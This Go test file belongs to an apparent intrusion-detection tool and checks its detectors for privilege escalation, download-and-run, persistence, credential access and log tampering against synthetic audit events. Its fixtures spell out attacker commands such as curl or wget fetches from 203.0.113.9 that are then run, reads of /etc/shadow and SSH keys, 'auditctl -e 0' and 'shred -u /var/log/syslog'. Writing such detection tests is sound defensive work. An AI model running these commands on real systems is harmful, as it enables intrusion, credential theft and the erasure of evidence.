package detect

import (
	"fmt"
	"strings"
	"testing"

	"github.com/Vasant18/inquest/event"
)

func TestFirstUseOfSudo(t *testing.T) {
	b := newTB(t)
	b.add(h(5), event.Sudo, event.Event{AUID: "admin", User: "root", Cmd: "apt update", Outcome: "success", Attrs: kv{"service": "sudo"}})
	b.add(h(30), event.Sudo, event.Event{AUID: "admin", User: "root", Cmd: "apt update", Outcome: "success"})      // not new
	b.add(h(31), event.Sudo, event.Event{AUID: "deploy", User: "root", Cmd: "cat /var/log/x", Outcome: "success"}) // new
	b.add(h(33), event.Sudo, event.Event{AUID: "mallory", User: "root", Cmd: "/bin/bash -i", Outcome: "success"})  // new, a shell
	b.add(h(34), event.Sudo, event.Event{AUID: "trent", User: "root", Cmd: "/usr/bin/su -", Outcome: "success"})
	fs := only(b.run(), "privilege-escalation")
	if len(fs) != 3 || fs[2].Severity != High {
		t.Fatalf("%d findings", len(fs))
	}
	if fs[0].Attrs["user"] != "deploy" || fs[0].Severity != Medium || fs[0].Stage != Privilege || fs[0].Technique != "T1548.003" || fs[0].Confidence != 0.6 {
		t.Fatalf("%+v", fs[0])
	}
	if fs[1].Attrs["user"] != "mallory" || fs[1].Severity != High {
		t.Fatalf("a shell as root is worse: %+v", fs[1])
	}
}

func TestSudoThatIsNotAFirstUse(t *testing.T) {
	for name, build := range map[string]func(*tb){
		"a failed sudo":       func(b *tb) { b.add(h(30), event.Sudo, event.Event{AUID: "x", Outcome: "failure"}) },
		"an ambiguous line":   func(b *tb) { b.add(h(30), event.Sudo, event.Event{AUID: "x", Attrs: kv{"ambiguous": "yes"}}) },
		"inside the baseline": func(b *tb) { b.add(h(5), event.Sudo, event.Event{AUID: "x", Outcome: "success"}) },
		"no login user known": func(b *tb) { b.add(h(30), event.Sudo, event.Event{Outcome: "success"}) },
		"used on another host": func(b *tb) {
			b.add(h(5), event.Sudo, event.Event{Host: "db1", AUID: "x", Outcome: "success"})
			b.add(h(30), event.Sudo, event.Event{Host: "db1", AUID: "x", Outcome: "success"})
		},
		"su in the baseline": func(b *tb) {
			b.add(h(5), event.PrivChange, event.Event{AUID: "x", User: "root", Outcome: "success"})
			b.add(h(30), event.Sudo, event.Event{AUID: "x", Outcome: "success"})
		},
	} {
		t.Run(name, func(t *testing.T) {
			b := newTB(t)
			build(b)
			none(t, b.run(), "privilege-escalation")
		})
	}
}

func TestSudoFromAuditLogUsesNumbersThatAreResolved(t *testing.T) {
	b := newTB(t)
	b.add(h(1), event.SessionOpen, event.Event{User: "alice", UID: "1001"})
	b.add(h(30), event.Sudo, event.Event{AUID: "1001", UID: "1001", Cmd: "id"})
	if f := one(t, b.run(), "privilege-escalation"); f.Attrs["user"] != "alice" {
		t.Fatalf("%+v", f)
	}
}

func TestRunningAsRootWithoutSudo(t *testing.T) {
	b := newTB(t)
	b.add(h(30), event.Exec, event.Event{PID: 5, UID: "1001", Exe: "/tmp/.x/exploit", Cmd: "x", Attrs: kv{"euid": "0"}})
	b.add(h(30), event.Exec, event.Event{PID: 6, UID: "1001", Exe: "/usr/bin/sudo", Cmd: "sudo id", Attrs: kv{"euid": "0"}})
	b.add(h(30), event.Exec, event.Event{PID: 7, UID: "0", Exe: "/bin/sh", Cmd: "sh", Attrs: kv{"euid": "0"}})
	b.add(h(30), event.Exec, event.Event{PID: 8, UID: "1001", Exe: "/bin/ls", Cmd: "ls", Attrs: kv{"euid": "1001"}})
	b.add(h(30), event.Exec, event.Event{PID: 9, Exe: "/bin/ls", Cmd: "ls", Attrs: kv{"euid": "0"}}) // no real user known
	f := one(t, b.run(), "privilege-escalation")
	if f.Severity != High || f.Technique != "T1548.001" || f.Count != 1 {
		t.Fatalf("%+v", f)
	}
}

func TestExecFromWritableDirectories(t *testing.T) {
	b := newTB(t)
	b.add(h(30), event.Exec, event.Event{PID: 1, User: "alice", Exe: "/tmp/build/test", Cmd: "test"})
	b.add(h(31), event.Exec, event.Event{PID: 2, User: "alice", Exe: "/tmp/build/test2", Cmd: "test2"})
	b.add(h(32), event.Exec, event.Event{PID: 3, User: "alice", Exe: "/home/alice/.cache/x/miner", Cmd: "miner"})
	b.add(h(33), event.Exec, event.Event{PID: 4, User: "alice", Exe: "/usr/bin/ls", Cmd: "ls"})
	b.add(h(34), event.Exec, event.Event{PID: 5, User: "alice", Exe: "", Cmd: "/dev/shm/payload -x"})
	fs := only(b.run(), "exec-from-writable")
	if len(fs) != 3 {
		t.Fatalf("%d findings: one per directory", len(fs))
	}
	var hiddenOne, tmp Finding
	for _, f := range fs {
		switch {
		case strings.Contains(f.Attrs["dir"], ".cache"):
			hiddenOne = f
		case f.Attrs["dir"] == "/tmp/build":
			tmp = f
		}
	}
	if hiddenOne.Severity != High || tmp.Severity != Medium || tmp.Count != 2 {
		t.Fatalf("%+v %+v", hiddenOne, tmp)
	}
}

func TestADeveloperBuildingInTmpIsNotFlaggedButAHiddenDirectoryStillIs(t *testing.T) {
	b := newTB(t)
	for i := 0; i < 6; i++ {
		b.add(h(1+i), event.Exec, event.Event{PID: 10 + i, User: "dev", Exe: "/tmp/build/test", Cmd: "test"})
	}
	b.add(h(30), event.Exec, event.Event{PID: 50, User: "dev", Exe: "/tmp/build/test", Cmd: "test"})
	b.add(h(31), event.Exec, event.Event{PID: 51, User: "dev", Exe: "/home/dev/.hidden/x", Cmd: "x"})
	b.add(h(31), event.Exec, event.Event{PID: 52, User: "stranger", Exe: "/tmp/build/test", Cmd: "test"})
	fs := only(b.run(), "exec-from-writable")
	if len(fs) != 2 {
		t.Fatalf("%d findings", len(fs))
	}
	for _, f := range fs {
		if f.Attrs["user"] == "dev" && !strings.Contains(f.Attrs["dir"], ".hidden") {
			t.Fatalf("a developer's usual build was flagged: %+v", f)
		}
	}
}

func TestDownloadAndRunFromFileEvents(t *testing.T) {
	b := newTB(t)
	b.add(h(30), event.FileCreate, event.Event{PID: 9, Exe: "/usr/bin/curl", Path: "/tmp/.x/miner"})
	b.add(h(30)+s(2), event.FileChmod, event.Event{PID: 8, Path: "/tmp/.x/miner", Attrs: kv{"mode": "0755"}})
	b.add(h(30)+s(5), event.Exec, event.Event{PID: 10, Exe: "/tmp/.x/miner", Cmd: "/tmp/.x/miner"})
	f := one(t, b.run(), "download-and-run")
	if f.Severity != High || f.Technique != "T1105" || f.Stage != Execution || f.Count != 3 || f.Attrs["file"] != "/tmp/.x/miner" {
		t.Fatalf("%+v", f)
	}
}

func TestDownloadAndRunFromCommandLines(t *testing.T) {
	b := newTB(t)
	b.add(h(30), event.Exec, event.Event{PID: 9, Exe: "/usr/bin/curl", Cmd: "curl -s -o payload.bin http://203.0.113.9/a", Attrs: kv{"cwd": "/tmp"}})
	b.add(h(30)+s(3), event.Exec, event.Event{PID: 10, Exe: "/bin/chmod", Cmd: "chmod +x /tmp/payload.bin"})
	b.add(h(30)+s(6), event.Exec, event.Event{PID: 11, Exe: "/tmp/payload.bin", Cmd: "/tmp/payload.bin --go"})
	b.add(h(31), event.Exec, event.Event{PID: 12, Exe: "/usr/bin/wget", Cmd: "wget -O /var/tmp/w.sh http://203.0.113.9/w"})
	b.add(h(31)+s(4), event.Exec, event.Event{PID: 13, Exe: "/var/tmp/w.sh", Cmd: "/var/tmp/w.sh"})
	b.add(h(32), event.Exec, event.Event{PID: 14, Exe: "/usr/bin/wget", Cmd: "wget http://203.0.113.9/dir/setup.run", Attrs: kv{"cwd": "/opt"}})
	b.add(h(32)+s(4), event.Exec, event.Event{PID: 15, Exe: "/opt/setup.run", Cmd: "/opt/setup.run"})
	fs := only(b.run(), "download-and-run")
	if len(fs) != 3 {
		t.Fatalf("%d findings", len(fs))
	}
	if fs[0].Attrs["file"] != "/tmp/payload.bin" || fs[0].Count != 3 || fs[1].Attrs["file"] != "/var/tmp/w.sh" || fs[2].Attrs["file"] != "/opt/setup.run" {
		t.Fatalf("%+v", fs)
	}
}

func TestDownloadAndRunNeedsTheSameFileSoonAfter(t *testing.T) {
	for name, build := range map[string]func(*tb){
		"run two hours later": func(b *tb) {
			b.add(h(30), event.FileCreate, event.Event{Exe: "/usr/bin/curl", Path: "/tmp/x"})
			b.add(h(32), event.Exec, event.Event{PID: 1, Exe: "/tmp/x", Cmd: "/tmp/x"})
		},
		"run before the download": func(b *tb) {
			b.add(h(30), event.Exec, event.Event{PID: 1, Exe: "/tmp/x", Cmd: "/tmp/x"})
			b.add(h(31), event.FileCreate, event.Event{Exe: "/usr/bin/curl", Path: "/tmp/x"})
		},
		"another file run": func(b *tb) {
			b.add(h(30), event.FileCreate, event.Event{Exe: "/usr/bin/curl", Path: "/tmp/x"})
			b.add(h(30)+s(1), event.Exec, event.Event{PID: 1, Exe: "/tmp/y", Cmd: "/tmp/y"})
		},
		"a download by a person": func(b *tb) {
			b.add(h(30), event.FileCreate, event.Event{Exe: "/usr/bin/vim", Path: "/tmp/x"})
			b.add(h(30)+s(1), event.Exec, event.Event{PID: 1, Exe: "/tmp/x", Cmd: "/tmp/x"})
		},
		"a download to stdout": func(b *tb) {
			b.add(h(30), event.Exec, event.Event{PID: 1, Exe: "/usr/bin/curl", Cmd: "curl -o - http://203.0.113.9/a", Attrs: kv{"cwd": "/tmp"}})
			b.add(h(30)+s(1), event.Exec, event.Event{PID: 2, Exe: "/tmp/-", Cmd: "/tmp/-"})
		},
		"a relative target with no known directory": func(b *tb) {
			b.add(h(30), event.Exec, event.Event{PID: 1, Exe: "/usr/bin/curl", Cmd: "curl -o x http://203.0.113.9/a"})
			b.add(h(30)+s(1), event.Exec, event.Event{PID: 2, Exe: "x", Cmd: "x"})
		},
		"a file that is not made executable and not run": func(b *tb) {
			b.add(h(30), event.FileCreate, event.Event{Exe: "/usr/bin/curl", Path: "/tmp/x"})
			b.add(h(30)+s(1), event.FileChmod, event.Event{Path: "/tmp/x", Attrs: kv{"mode": "0644"}})
		},
	} {
		t.Run(name, func(t *testing.T) {
			b := newTB(t)
			build(b)
			none(t, b.run(), "download-and-run")
		})
	}
}

func TestShellSplitAndChmodTargets(t *testing.T) {
	got := shellSplit(`curl -o 'two words' 'it'\''s' plain ''`)
	want := []string{"curl", "-o", "two words", "it's", "plain", ""}
	if fmt.Sprint(got) != fmt.Sprint(want) {
		t.Fatalf("%q", got)
	}
	for cmd, want := range map[string]string{
		"chmod +x /tmp/a": "/tmp/a", "chmod 755 /tmp/a": "/tmp/a", "chmod u+x,g+x /tmp/a": "/tmp/a", "chmod -R +x /tmp/a": "/tmp/a",
		"chmod 644 /tmp/a": "", "chmod -x /tmp/a": "", "ls /tmp/a": "", "chmod +x": "",
	} {
		if got := chmodTarget(&event.Event{Cmd: cmd}); got != want {
			t.Errorf("%q: %q, want %q", cmd, got, want)
		}
	}
	if got := chmodTarget(&event.Event{Cmd: "chmod +x run.sh", Attrs: kv{"cwd": "/srv/../opt"}}); got != "/opt/run.sh" {
		t.Errorf("%q", got)
	}
}

func TestPersistencePlaces(t *testing.T) {
	b := newTB(t)
	b.add(h(30), event.FileWrite, event.Event{PID: 1, User: "alice", Exe: "/bin/sh", Path: "/etc/cron.d/update"})
	b.add(h(30), event.FileCreate, event.Event{PID: 1, User: "alice", Exe: "/bin/sh", Path: "/var/spool/cron/crontabs/alice"})
	b.add(h(31), event.FileWrite, event.Event{PID: 2, User: "alice", Exe: "/bin/bash", Path: "/home/alice/.ssh/authorized_keys"})
	b.add(h(32), event.FileCreate, event.Event{PID: 3, User: "root", Exe: "/bin/cp", Path: "/etc/systemd/system/miner.service"})
	b.add(h(33), event.FileWrite, event.Event{PID: 4, User: "alice", Exe: "/bin/bash", Path: "/home/alice/.bashrc"})
	b.add(h(34), event.FileWrite, event.Event{PID: 5, User: "root", Exe: "/bin/sh", Path: "/etc/ld.so.preload"})
	b.add(h(35), event.FileRename, event.Event{PID: 6, User: "root", Exe: "/bin/mv", Path: "/tmp/x", NewPath: "/etc/rc.local"})
	fs := only(b.run(), "persistence")
	if len(fs) != 6 {
		t.Fatalf("%d findings: %v", len(fs), func() []string {
			var o []string
			for _, f := range fs {
				o = append(o, f.Summary)
			}
			return o
		}())
	}
	techs := map[string]string{}
	for _, f := range fs {
		techs[f.Attrs["place"]] = f.Technique
		if f.Severity != High || f.Stage != Persistence {
			t.Fatalf("%+v", f)
		}
	}
	for place, tech := range map[string]string{"cron": "T1053.003", "systemd unit": "T1543.002", "authorized key": "T1098.004", "shell startup file": "T1546.004", "preload library": "T1574.006", "init script": "T1037"} {
		if techs[place] != tech {
			t.Errorf("%s: %q", place, techs[place])
		}
	}
	for _, f := range fs {
		if f.Attrs["place"] == "cron" && f.Count != 2 {
			t.Errorf("two cron files by one actor are one finding: %d", f.Count)
		}
	}
}

func TestPersistenceIgnoresPackageManagersAndOtherPlaces(t *testing.T) {
	b := newTB(t)
	b.add(h(30), event.FileWrite, event.Event{Exe: "/usr/bin/dpkg", Path: "/etc/cron.d/logrotate"})
	b.add(h(30), event.FileWrite, event.Event{Exe: "/usr/bin/ansible", Path: "/etc/systemd/system/app.service"})
	b.add(h(30), event.FileRead, event.Event{Exe: "/bin/cat", Path: "/etc/cron.d/x"})
	b.add(h(30), event.FileWrite, event.Event{Exe: "/bin/sh", Path: "/etc/hosts"})
	b.add(h(30), event.FileWrite, event.Event{Exe: "/bin/sh", Path: "/home/alice/notes/.bashrc.txt"})
	none(t, b.run(), "persistence")
}

func TestPersistenceThroughAnUnresolvedPathIsLessSure(t *testing.T) {
	b := newTB(t)
	b.add(h(30), event.FileWrite, event.Event{PID: 1, Exe: "/bin/sh", Path: "authorized_keys", Attrs: kv{"path_unresolved": "yes"}})
	f := one(t, b.run(), "persistence")
	if f.Confidence != 0.5 {
		t.Fatalf("%+v", f)
	}
	b = newTB(t)
	b.add(h(30), event.FileWrite, event.Event{PID: 1, Exe: "/bin/sh", Path: "notes.txt", Attrs: kv{"path_unresolved": "yes"}})
	none(t, b.run(), "persistence")
}

func TestAccountsMadeOrGivenAdminRights(t *testing.T) {
	b := newTB(t)
	b.add(h(30), event.AccountCreate, event.Event{User: "eve", UID: "1002", Attrs: kv{"shell": "/bin/bash"}})
	b.add(h(31), event.AccountCreate, event.Event{Host: "db1", User: "svc", Attrs: kv{"shell": "/usr/sbin/nologin"}})
	b.add(h(32), event.AccountModify, event.Event{User: "eve", Attrs: kv{"action": "add-to-group", "group": "sudo"}})
	b.add(h(33), event.AccountModify, event.Event{User: "bob", Attrs: kv{"action": "add-to-group", "group": "staff"}})
	b.add(h(34), event.AccountModify, event.Event{User: "bob", Attrs: kv{"action": "password"}})
	fs := only(b.run(), "persistence")
	if len(fs) != 3 {
		t.Fatalf("%d findings", len(fs))
	}
	bySum := map[string]Finding{}
	for _, f := range fs {
		bySum[f.Technique+f.Host] = f
	}
	if bySum["T1136.001web1"].Severity != High || bySum["T1136.001db1"].Severity != Medium || bySum["T1098web1"].Severity != High {
		t.Fatalf("%+v", bySum)
	}
}

func TestCredentialAccess(t *testing.T) {
	b := newTB(t)
	b.add(h(30), event.FileRead, event.Event{PID: 1, User: "alice", Exe: "/bin/cat", Path: "/etc/shadow"})
	b.add(h(30), event.FileRead, event.Event{PID: 2, User: "alice", Exe: "/bin/cp", Path: "/home/bob/.ssh/id_ed25519"})
	b.add(h(30), event.FileRead, event.Event{PID: 3, User: "alice", Exe: "/usr/bin/python3", Path: "/home/bob/.aws/credentials"})
	b.add(h(31), event.Exec, event.Event{PID: 4, User: "alice", Exe: "/bin/cat", Cmd: "cat /etc/gshadow"})
	fs := only(b.run(), "credential-access")
	if len(fs) != 3 {
		t.Fatalf("%d findings", len(fs))
	}
	by := map[string]Finding{}
	for _, f := range fs {
		by[f.Attrs["secret"]] = f
	}
	if by["password hashes"].Count != 2 || by["password hashes"].Severity != High || by["password hashes"].Technique != "T1003.008" ||
		by["private SSH keys"].Technique != "T1552.004" || by["cloud and tool credentials"].Severity != Medium {
		t.Fatalf("%+v", by)
	}
}

func TestCredentialFilesReadByTheirOwnProgramsAreNotFlagged(t *testing.T) {
	b := newTB(t)
	b.add(h(30), event.FileRead, event.Event{Exe: "/usr/sbin/sshd", Path: "/etc/shadow"})
	b.add(h(30), event.FileRead, event.Event{Exe: "/sbin/unix_chkpwd", Path: "/etc/shadow"})
	b.add(h(30), event.FileRead, event.Event{Exe: "/usr/bin/ssh", Path: "/home/alice/.ssh/id_rsa"})
	b.add(h(30), event.FileRead, event.Event{Exe: "/bin/cat", Path: "/home/alice/.ssh/id_rsa.pub"})
	b.add(h(30), event.FileRead, event.Event{Exe: "/usr/bin/aws", Path: "/home/alice/.aws/credentials"})
	b.add(h(30), event.FileRead, event.Event{Exe: "/bin/cat", Path: "/etc/passwd"})
	b.add(h(31), event.Exec, event.Event{Exe: "/bin/ls", Cmd: "ls /etc/shadow"})
	b.add(h(31), event.Exec, event.Event{Exe: "/bin/cat", Cmd: "cat notes.txt"})
	none(t, b.run(), "credential-access")
}

func TestCredentialAccessByAnUnresolvedName(t *testing.T) {
	b := newTB(t)
	b.add(h(30), event.FileRead, event.Event{PID: 1, Exe: "/bin/cat", Path: "shadow", Attrs: kv{"path_unresolved": "yes"}})
	f := one(t, b.run(), "credential-access")
	if f.Confidence != 0.5 {
		t.Fatalf("%+v", f)
	}
}

func TestDefenseEvasion(t *testing.T) {
	b := newTB(t)
	b.add(h(30), event.LogTamper, event.Event{Attrs: kv{"what": "auditing disabled"}})
	b.add(h(31), event.FileDelete, event.Event{PID: 1, User: "alice", Exe: "/bin/rm", Path: "/var/log/auth.log"})
	b.add(h(31), event.FileDelete, event.Event{PID: 1, User: "alice", Exe: "/bin/rm", Path: "/home/alice/.bash_history"})
	b.add(h(32), event.Exec, event.Event{PID: 2, User: "alice", Exe: "/usr/sbin/auditctl", Cmd: "auditctl -e 0"})
	b.add(h(33), event.Exec, event.Event{PID: 3, User: "alice", Exe: "/usr/bin/systemctl", Cmd: "systemctl stop rsyslog.service"})
	b.add(h(34), event.Exec, event.Event{PID: 4, User: "alice", Exe: "/bin/bash", Cmd: "bash -c 'history -c'"})
	b.add(h(35), event.Exec, event.Event{PID: 5, User: "alice", Exe: "/usr/bin/shred", Cmd: "shred -u /var/log/syslog"})
	b.add(h(36), event.FileRename, event.Event{PID: 6, User: "alice", Exe: "/bin/mv", Path: "/var/log/wtmp", NewPath: "/tmp/w"})
	fs := only(b.run(), "defense-evasion")
	hows := map[string]bool{}
	for _, f := range fs {
		hows[f.Attrs["how"]] = true
		if f.Severity != High || f.Stage != Evasion {
			t.Fatalf("%+v", f)
		}
	}
	for _, want := range []string{"logging stopped", "log or history removed", "auditing turned off", "logging service stopped by command", "shell history turned off or cleared", "log or history destroyed by command"} {
		if !hows[want] {
			t.Errorf("missing %q in %v", want, hows)
		}
	}
	for _, f := range fs {
		if f.Attrs["how"] == "logging stopped" && f.Technique != "T1562.001" || f.Attrs["how"] == "log or history removed" && f.Technique != "T1070" {
			t.Errorf("%s: %s", f.Attrs["how"], f.Technique)
		}
	}
}

func TestOrdinaryLogHandlingIsNotEvasion(t *testing.T) {
	b := newTB(t)
	b.add(h(30), event.FileDelete, event.Event{Exe: "/usr/sbin/logrotate", Path: "/var/log/syslog.7.gz"})
	b.add(h(30), event.FileRename, event.Event{Exe: "/usr/sbin/logrotate", Path: "/var/log/syslog", NewPath: "/var/log/syslog.1"})
	b.add(h(30), event.FileDelete, event.Event{Exe: "/bin/rm", Path: "/tmp/x"})
	b.add(h(30), event.FileWrite, event.Event{Exe: "/usr/sbin/rsyslogd", Path: "/var/log/syslog"})
	b.add(h(30), event.Exec, event.Event{Exe: "/usr/sbin/auditctl", Cmd: "auditctl -l"})
	b.add(h(30), event.Exec, event.Event{Exe: "/usr/bin/systemctl", Cmd: "systemctl restart nginx"})
	b.add(h(30), event.Exec, event.Event{Exe: "/usr/bin/systemctl", Cmd: "systemctl status rsyslog"})
	b.add(h(30), event.Exec, event.Event{Exe: "/bin/rm", Cmd: "rm /tmp/old.log"})
	b.add(h(30), event.Exec, event.Event{Exe: "/bin/bash", Cmd: "bash -c ls"})
	none(t, b.run(), "defense-evasion")
}
